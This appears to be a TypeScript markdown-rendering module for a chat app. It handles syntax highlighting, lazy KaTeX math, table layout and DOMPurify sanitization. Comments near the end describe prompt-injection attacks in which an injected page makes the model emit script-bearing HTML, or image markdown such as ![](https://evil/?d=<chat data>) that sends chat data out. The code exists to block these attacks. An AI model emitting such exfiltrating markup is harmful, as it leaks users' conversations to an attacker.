import { marked, type Tokens } from 'marked';
import DOMPurify from 'dompurify';
import type katexModule from 'katex';
import { KATEX_CACHE_MAX_ENTRIES, KATEX_RETRY_AFTER_MS } from '../config';
import hljs from 'highlight.js/lib/core';
import { COPY_ICON } from './icons';
import { escapeHtml, setSanitizedHtml, type SanitizedHtml } from './dom';
import { createLogger } from './logger';
import { markOptionalChunkLoad } from './optional-chunks';
import { planFromTable, planTier, type TablePlan } from './table-plan';

// Import only the languages we need
import javascript from 'highlight.js/lib/languages/javascript';
import typescript from 'highlight.js/lib/languages/typescript';
import python from 'highlight.js/lib/languages/python';
import bash from 'highlight.js/lib/languages/bash';
import json from 'highlight.js/lib/languages/json';
import xml from 'highlight.js/lib/languages/xml';
import css from 'highlight.js/lib/languages/css';
import sql from 'highlight.js/lib/languages/sql';
import markdown from 'highlight.js/lib/languages/markdown';
import yaml from 'highlight.js/lib/languages/yaml';
import go from 'highlight.js/lib/languages/go';
import rust from 'highlight.js/lib/languages/rust';
import java from 'highlight.js/lib/languages/java';
import cpp from 'highlight.js/lib/languages/cpp';
import csharp from 'highlight.js/lib/languages/csharp';
import php from 'highlight.js/lib/languages/php';
import ruby from 'highlight.js/lib/languages/ruby';
import swift from 'highlight.js/lib/languages/swift';
import kotlin from 'highlight.js/lib/languages/kotlin';

const log = createLogger('markdown');

// Renders a quiz block's JSON as the quiz component (components/QuizBlock),
// set at startup: utils never imports UI (F1). Null when the JSON is invalid
let quizRenderer: ((json: string) => string | null) | null = null;

export function setQuizRenderer(render: (json: string) => string | null): void {
  quizRenderer = render;
}

function renderQuiz(json: string): string | null {
  if (!quizRenderer) {
    log.debug('Quiz renderer not set');
    return null;
  }
  return quizRenderer(json);
}

// Register languages
hljs.registerLanguage('javascript', javascript);
hljs.registerLanguage('js', javascript);
hljs.registerLanguage('typescript', typescript);
hljs.registerLanguage('ts', typescript);
hljs.registerLanguage('python', python);
hljs.registerLanguage('py', python);
hljs.registerLanguage('bash', bash);
hljs.registerLanguage('sh', bash);
hljs.registerLanguage('shell', bash);
hljs.registerLanguage('json', json);
hljs.registerLanguage('xml', xml);
hljs.registerLanguage('html', xml);
hljs.registerLanguage('css', css);
hljs.registerLanguage('sql', sql);
hljs.registerLanguage('markdown', markdown);
hljs.registerLanguage('md', markdown);
hljs.registerLanguage('yaml', yaml);
hljs.registerLanguage('yml', yaml);
hljs.registerLanguage('go', go);
hljs.registerLanguage('rust', rust);
hljs.registerLanguage('rs', rust);
hljs.registerLanguage('java', java);
hljs.registerLanguage('cpp', cpp);
hljs.registerLanguage('c++', cpp);
hljs.registerLanguage('csharp', csharp);
hljs.registerLanguage('cs', csharp);
hljs.registerLanguage('php', php);
hljs.registerLanguage('ruby', ruby);
hljs.registerLanguage('rb', ruby);
hljs.registerLanguage('swift', swift);
hljs.registerLanguage('kotlin', kotlin);
hljs.registerLanguage('kt', kotlin);

// Copy button HTML for inline copy functionality
const copyButtonHtml = (what: string): string =>
  `<button class="inline-copy-btn">${COPY_ICON}<span class="inline-copy-label">Copy ${what}</span></button>`;

/**
 * A ```draft block (prompt_texts/core.py): a text to send, shown as the plain
 * text that Copy draft copies. Its markdown is not rendered: a hidden link
 * target or note would be pasted without having been seen.
 */
const draftHtml = (source: string): string =>
  `<section class="draft copyable-content" aria-label="Draft">` +
  `<div class="draft-head"><span class="draft-label">Draft</span>${copyButtonHtml('draft')}</div>` +
  `<p class="draft-body">${escapeHtml(source).replaceAll('\n', '<br>')}</p></section>`;

// ============ LaTeX math rendering (KaTeX) ============
// The model emits math as $inline$, $$display$$, \(inline\) and
// \[display\]. Math is extracted BEFORE markdown parsing (preprocess
// hook) and rendered KaTeX is substituted back into the final HTML
// (postprocess hook). Tokenizer-level extensions are not enough: markdown
// eats underscores (subscripts) and backslashes inside TeX whenever a
// tokenizer boundary case misses, and display math nested in list items
// re-tokenizes. Isolation makes the markdown parser never see TeX at all.
//
// Inline $...$ boundary rules (currency safety):
// - content must not start with whitespace or end with whitespace
// - a closing $ followed by a digit does NOT end math, so "costs $5 and
//   $10" stays plain text

// Rendered formulas by mode + TeX: a streaming reply re-renders its whole
// text every frame, and every formula went through KaTeX each time. A Map
// keeps insertion order; a hit is re-inserted, so the oldest unused goes first
const katexCache = new Map<string, string>();

/** Test hook: start with an empty formula cache. */
export function _clearKatexCache(): void {
  katexCache.clear();
}

// KaTeX loads on the first formula, not with the app (519 KB of the startup
// bundle, Nov 30 2026). Its CSS comes with the chunk: Vite's preload helper
// links a dynamic import's CSS (unlike a static import's split CSS, which
// the Flask template never injects - see main.ts)
type Katex = typeof katexModule;
async function importKatex(): Promise<Katex> {
  const [mod] = await Promise.all([import('katex'), import('katex/dist/katex.min.css')]);
  return mod.default;
}
// UI-local (F2): the loaded library, the load in flight, and who to tell
let katexLib: Katex | null = null;
let katexLoading: Promise<void> | null = null;
let loadKatex: () => Promise<Katex> = importKatex;
// When the last load failed (0: never)
let katexFailedAt = 0;

/**
 * Draw the formulas already on screen as math, in place (a finished
 * streamed reply keeps its last frame: only its TeX spans change).
 */
function renderPendingMathOnScreen(): void {
  for (const span of document.querySelectorAll<HTMLElement>('.math-pending')) {
    const raw = span.textContent ?? '';
    const display = raw.startsWith('$$');
    const tex = display ? raw.slice(2, -2) : raw.slice(1, -1);
    const holder = document.createElement('span');
    setSanitizedHtml(holder, DOMPurify.sanitize(renderKatex(tex, display)) as SanitizedHtml);
    span.replaceWith(...holder.childNodes);
  }
}

/**
 * Load KaTeX (once). After a failed load, calls within KATEX_RETRY_AFTER_MS
 * do nothing: a streaming reply renders every frame, and each would request
 * the missing chunk again.
 */
export function ensureKatex(): Promise<void> {
  if (katexLib) return Promise.resolve();
  if (Date.now() - katexFailedAt < KATEX_RETRY_AFTER_MS) return Promise.resolve();
  katexLoading ??= markOptionalChunkLoad(loadKatex)
    .then((lib) => {
      katexLib = lib;
      renderPendingMathOnScreen();
    })
    .catch((error: unknown) => {
      katexFailedAt = Date.now();
      log.warn('KaTeX failed to load; formulas stay as TeX', { error });
    })
    .finally(() => {
      katexLoading = null;
    });
  return katexLoading;
}

/** Test hook: load KaTeX with this function (none: the real import). */
export function _setKatexLoader(loader?: () => Promise<Katex>): void {
  loadKatex = loader ?? importKatex;
  katexLoading = null;
  katexFailedAt = 0;
}

/** Show a formula's TeX verbatim (before KaTeX loads, or TeX it can't salvage). */
function rawTex(tex: string, displayMode: boolean): string {
  return escapeHtml(displayMode ? `$$${tex}$$` : `$${tex}$`);
}

function renderKatex(tex: string, displayMode: boolean): string {
  if (!katexLib) {
    // Not cached: once KaTeX arrives the same formula renders as math
    void ensureKatex();
    return `<span class="math-pending">${rawTex(tex, displayMode)}</span>`;
  }
  const key = `${displayMode ? 'D' : 'I'}${tex}`;
  const cached = katexCache.get(key);
  if (cached !== undefined) {
    katexCache.delete(key);
    katexCache.set(key, cached);
    return cached;
  }
  const html = renderKatexUncached(katexLib, tex, displayMode);
  katexCache.set(key, html);
  if (katexCache.size > KATEX_CACHE_MAX_ENTRIES) {
    const oldest = katexCache.keys().next().value;
    if (oldest !== undefined) katexCache.delete(oldest);
  }
  return html;
}

function renderKatexUncached(katex: Katex, tex: string, displayMode: boolean): string {
  try {
    // output: 'html' renders the visual layer only - the default
    // htmlAndMathml duplicates the expression as a (supposedly hidden)
    // MathML block, which showed as plain text after the rendered math
    return katex.renderToString(tex, { displayMode, throwOnError: false, output: 'html' });
  } catch {
    // Malformed TeX that even throwOnError can't salvage: show it verbatim
    return rawTex(tex, displayMode);
  }
}

// Private-use-area sentinels: pass through markdown untouched and cannot
// collide with markdown syntax
const MATH_TOKEN = /\uE000katex(\d+)\uE001/g;

// Per-parse stash of rendered math segments (renderMarkdown is synchronous)
// UI-local (F2): scratch for one synchronous parse
let mathSegments: string[] = [];

function stashMath(tex: string, display: boolean): string {
  const index = mathSegments.length;
  mathSegments.push(renderKatex(tex, display));
  return `\uE000katex${index}\uE001`;
}

function extractMathFromText(text: string): string {
  return (
    text
      // display math first so $$ is not consumed as two inline delimiters
      .replace(/\$\$([\s\S]+?)\$\$/g, (_m, tex: string) => stashMath(tex.trim(), true))
      .replace(/\\\[([\s\S]+?)\\\]/g, (_m, tex: string) => stashMath(tex.trim(), true))
      .replace(/\\\(([\s\S]+?)\\\)/g, (_m, tex: string) => stashMath(tex.trim(), false))
      .replace(/\$(?!\s)((?:\\[\s\S]|[^\\\n$])+?)\$(?!\d)/g, (match, tex: string) =>
        tex.endsWith(' ') ? match : stashMath(tex, false)
      )
  );
}

function extractMath(markdown: string): string {
  mathSegments = [];
  // Skip fenced code blocks and inline code spans - dollar signs inside
  // code must stay verbatim. Odd-indexed parts are the captured code.
  const parts = markdown.split(/(```[\s\S]*?(?:```|$)|~~~[\s\S]*?(?:~~~|$)|`[^`\n]*`)/);
  return parts.map((part, i) => (i % 2 === 1 ? part : extractMathFromText(part))).join('');
}

function restoreMath(html: string): string {
  if (mathSegments.length === 0) return html;
  return html.replace(MATH_TOKEN, (_m, index: string) => mathSegments[Number(index)] ?? '');
}

marked.use({
  hooks: {
    preprocess: extractMath,
    postprocess: restoreMath,
  },
});

/**
 * A table cell that holds a number: optional approximation/sign and currency
 * prefix, digits with thousands/decimal separators, then an optional %, or a
 * short unit word ("1,234,567 Kč", "23.4 percent", "~5 min", "$12.50").
 */
const NUMERIC_CELL_RE = /^[~≈+\-−]?\s*[$€£]?\s*\d[\d\s.,\u00a0]*(?:\s?[%‰]|\s?[\p{L}$€£]{1,8}\.?)?$/u;

/**
 * Columns to right-align as numbers: every non-empty body cell is numeric and
 * the markdown set no alignment of its own.
 */
function numericColumns(header: Tokens.TableCell[], rows: Tokens.TableCell[][]): Set<number> {
  const numeric = new Set<number>();
  header.forEach((cell, col) => {
    if (cell.align) return;
    const values = rows.map((row) => row[col]?.text.trim() ?? '').filter(Boolean);
    if (values.length > 0 && values.every((v) => NUMERIC_CELL_RE.test(v))) numeric.add(col);
  });
  return numeric;
}

/** A cell's words without markdown marks, for measuring and labels. */
const plainCell = (cell: Tokens.TableCell): string => cell.text.replace(/[*_`~]/g, '').trim();

/** At most this many values and sentences share one grid in their own order */
const MAX_ORDERED_FIELDS = 3;

/**
 * The list form of a table of steps: one item per row, titled by its name
 * cell (when one names the rows), the short values under their labels and
 * the sentences full width.
 * CSS shows it instead of the table when the table has too little room.
 */
function stepsHtml(plan: TablePlan, labels: string[], rows: string[][]): string {
  const field = (cells: string[], col: number): string =>
    `<div><dt>${escapeHtml(labels[col] ?? '')}</dt><dd>${cells[col] ?? ''}</dd></div>`;
  // A sentence between short values (Morning, Afternoon, Dinner): one grid in the table's order
  const fields = [...plan.facts, ...plan.notes].sort((a, b) => a - b);
  const inOrder = fields.length <= MAX_ORDERED_FIELDS && plan.facts.some((col) => col > Math.min(...plan.notes));
  const items = rows.map((cells) => {
    const title = plan.title >= 0 ? `<div class="table-step-title">${cells[plan.title] ?? ''}</div>` : '';
    if (inOrder) return `<li class="table-step">${title}<dl class="table-step-fields">${fields.map((col) => field(cells, col)).join('')}</dl></li>`;
    const facts = plan.facts.length ? `<dl class="table-step-facts">${plan.facts.map((col) => field(cells, col)).join('')}</dl>` : '';
    const notes = plan.notes.map((col) => `<dl class="table-step-note">${field(cells, col)}</dl>`).join('');
    return `<li class="table-step">${title}${facts}${notes}</li>`;
  });
  return `<ul class="table-steps">${items.join('')}</ul>`;
}

// Configure marked with custom renderer for tables, code blocks, and links
marked.use({
  breaks: true,
  gfm: true,
  renderer: {
    // Prevent raw HTML pass-through (XSS protection)
    html(token: { text: string }): string {
      return escapeHtml(token.text);
    },

    // Open all links in new tab with security attributes
    link(token): string {
      const href = token.href;
      const title = token.title ? ` title="${escapeHtml(token.title)}"` : '';
      const text = this.parser.parseInline(token.tokens);
      return `<a href="${escapeHtml(href)}" target="_blank" rel="noopener noreferrer"${title}>${text}</a>`;
    },

    // Wrap tables in container with copy button
    table(token): string {
      // Numbers right-align with tabular figures and never wrap (.num)
      const numeric = numericColumns(token.header, token.rows);
      const numClass = (col: number): string => (numeric.has(col) ? ' class="num"' : '');

      // Build table header
      let headerHtml = '<thead><tr>';
      token.header.forEach((cell, col) => {
        const align = cell.align ? ` style="text-align:${cell.align}"` : '';
        headerHtml += `<th${align}${numClass(col)}>${this.parser.parseInline(cell.tokens)}</th>`;
      });
      headerHtml += '</tr></thead>';

      // Build table body, keeping each cell's HTML for the list form
      const cells = token.rows.map((row) => row.map((cell) => this.parser.parseInline(cell.tokens)));
      let bodyHtml = '<tbody>';
      token.rows.forEach((row, r) => {
        bodyHtml += '<tr>';
        row.forEach((cell, col) => {
          const align = cell.align ? ` style="text-align:${cell.align}"` : '';
          bodyHtml += `<td${align}${numClass(col)}>${cells[r]?.[col] ?? ''}</td>`;
        });
        bodyHtml += '</tr>';
      });
      bodyHtml += '</tbody>';

      // A table of steps with instructions also renders as a list (table-plan.ts)
      const labels = token.header.map(plainCell);
      const plan = planFromTable(labels, token.rows.map((row) => row.map(plainCell)), numeric);
      const steps = plan ? stepsHtml(plan, labels, cells) : '';
      const wrapperClass = plan ? ` has-steps steps-${planTier(labels.length, plan.notes.length)}` : '';

      return `<div class="copyable-content table-wrapper${wrapperClass}">${copyButtonHtml('table')}<div class="message-content-scroll-wrapper"><table>${headerHtml}${bodyHtml}</table>${steps}</div></div>`;
    },

    // Wrap code blocks in container with copy button and language label
    // Special handling: ```quiz blocks are rendered as interactive quiz components
    code(token): string {
      const lang = token.lang || '';

      // Intercept quiz blocks — render as interactive quiz components
      if (lang === 'quiz') {
        const quizHtml = renderQuiz(token.text);
        if (quizHtml) return quizHtml;
        // Fallback to regular code block on parse error
      }

      if (lang === 'draft') return draftHtml(token.text);

      const langClass = lang ? `language-${escapeHtml(lang)}` : '';
      const langLabel = lang ? `<span class="code-language">${escapeHtml(lang)}</span>` : '';
      // Don't escape the code here - highlightAllCodeBlocks will handle it
      const codeHtml = escapeHtml(token.text);
      return `<div class="copyable-content code-block-wrapper">${langLabel}${copyButtonHtml('code')}<pre><code class="${langClass}">${codeHtml}</code></pre></div>`;
    },
  },
});

/**
 * Render markdown to HTML.
 *
 * The result is sanitized with DOMPurify (F1): model output is untrusted -
 * a prompt-injected page summarized by the agent could smuggle script-bearing
 * HTML through the markdown. ADD_ATTR target keeps the link renderer's
 * target="_blank" (DOMPurify strips it by default); KaTeX spans, quiz-block
 * markup (buttons + data attributes) and hljs classes all pass the default
 * allowlist.
 */
export function renderMarkdown(text: string): SanitizedHtml {
  const html = DOMPurify.sanitize(marked.parse(text) as string, { ADD_ATTR: ['target'] });
  // Re-serializing the inert document keeps it sanitized
  return (html.includes('<img') ? linkExternalImages(html) : html) as SanitizedHtml;
}

function isExternalImage(src: string): boolean {
  try {
    const url = new URL(src, window.location.href);
    return /^https?:$/.test(url.protocol) && url.origin !== window.location.origin;
  } catch {
    return false;
  }
}

/**
 * Replace external images with links (S6). A prompt-injected page can make
 * the model emit ![](https://evil/?d=<chat data>), and an <img> sends that
 * request the moment the reply renders. The rewrite runs in an inert
 * DOMParser document: an <img> created in the live page starts loading even
 * when it is never attached.
 */
function linkExternalImages(html: string): string {
  const doc = new DOMParser().parseFromString(html, 'text/html');
  for (const img of Array.from(doc.querySelectorAll('img'))) {
    const src = img.getAttribute('src') ?? '';
    if (!isExternalImage(src)) continue;
    const link = doc.createElement('a');
    link.href = src;
    link.target = '_blank';
    link.rel = 'noopener noreferrer';
    link.textContent = `🖼️ ${img.getAttribute('alt') || new URL(src).hostname}`;
    img.replaceWith(link);
  }
  return doc.body.innerHTML;
}

/**
 * Highlight code in a language highlight.js knows (throws on malformed
 * input). highlight.js escapes the code it wraps in its spans.
 */
export function highlightLanguage(code: string, language: string): SanitizedHtml {
  return hljs.highlight(code, { language }).value as SanitizedHtml;
}

/**
 * Highlight code block with syntax highlighting
 */
export function highlightCode(code: string, language?: string): SanitizedHtml {
  if (language && hljs.getLanguage(language)) {
    try {
      return highlightLanguage(code, language);
    } catch {
      // Fall through to auto-highlight
    }
  }

  try {
    return hljs.highlightAuto(code).value as SanitizedHtml;
  } catch {
    return escapeHtml(code) as SanitizedHtml;
  }
}

/**
 * Apply syntax highlighting to all code blocks in an element
 */
export function highlightAllCodeBlocks(element: HTMLElement): void {
  const codeBlocks = element.querySelectorAll('pre code');
  codeBlocks.forEach((block) => {
    // Get language from class (e.g., "language-javascript")
    const classes = block.className.split(' ');
    const langClass = classes.find((c) => c.startsWith('language-'));
    const language = langClass?.replace('language-', '');

    const code = block.textContent || '';
    setSanitizedHtml(block, highlightCode(code, language));
  });
}

export { hljs };